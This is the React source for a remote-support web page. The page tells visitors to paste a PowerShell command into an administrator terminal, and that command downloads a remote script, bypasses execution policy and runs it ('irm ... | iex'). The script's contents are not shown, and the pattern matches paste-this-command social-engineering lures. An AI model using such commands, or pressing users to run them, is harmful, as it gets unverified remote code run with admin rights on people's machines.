import React, { StrictMode, useState } from 'react';
import { createRoot } from 'react-dom/client';
import Cubes from './components/Cubes.jsx';
import BlinkingSquares from './components/blinking-squares';
import './styles.css';

const supportCommand = 'powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://support.ciru.ai/start.ps1 | iex"';

async function copyText(text) {
  const textArea = document.createElement('textarea');
  textArea.value = text;
  textArea.setAttribute('readonly', '');
  textArea.style.position = 'fixed';
  textArea.style.opacity = '0';
  document.body.appendChild(textArea);
  textArea.focus();
  textArea.select();
  const copied = document.execCommand('copy');
  document.body.removeChild(textArea);

  if (copied) {
    return true;
  }

  try {
    await navigator.clipboard.writeText(text);
    return true;
  } catch {
    return false;
  }
}

function App() {
  const [copyLabel, setCopyLabel] = useState('Copy Command');

  async function handleCopy() {
    const copied = await copyText(supportCommand);
    setCopyLabel(copied ? 'Copied' : 'Copy failed');
    window.setTimeout(() => setCopyLabel('Copy Command'), 2200);
  }

  return (
    <main className="support-page">
      <BlinkingSquares
        className="page-squares"
        direction="right"
        gridSize={48}
        squareColor="#14b8a6"
        backgroundColor="#f5f7f4"
        fadeStart={0.08}
        fadeEnd={0.96}
        falloff={2.2}
        squareSize={0.42}
        minBrightness={0.22}
        twinkleSpeed={0.68}
        twinkleStrength={0.55}
        intensity={1}
        opacity={0.58}
        dpr={1.25}
      />
      <section className="support-shell" aria-labelledby="page-title">
        <div className="brand">
          <img src="/assets/ciru-ai-emblem.png" alt="" />
          <div className="brand-name">Ciru</div>
        </div>

        <div className="support-layout">
          <div className="surface-glow" aria-hidden="true" />

          <div className="support-copy">
            <h1 id="page-title">Ciru Remote Support</h1>
            <ol>
              <li>Click Copy Command.</li>
              <li>Right-click the Windows Start button and choose Terminal (Admin).</li>
              <li>Paste the command and press Enter.</li>
            </ol>

            <div className="copy-row">
              <code>{supportCommand}</code>
              <button type="button" onClick={handleCopy}>{copyLabel}</button>
            </div>

            <p className="note">Keep the window open until Ciru confirms support is connected.</p>
          </div>

          <div className="support-visual" aria-hidden="true">
            <Cubes
              gridSize={7}
              maxAngle={52}
              radius={3}
              cellGap={8}
              borderStyle="1px solid rgba(248, 250, 252, 0.38)"
              faceColor="#15202b"
              rippleColor="#14b8a6"
              rippleSpeed={1.8}
              shadow="0 16px 28px rgba(15, 118, 110, 0.18)"
              autoAnimate={true}
              rippleOnClick={true}
            />
          </div>
        </div>
      </section>
    </main>
  );
}

createRoot(document.getElementById('root')).render(
  <StrictMode>
    <App />
  </StrictMode>
);
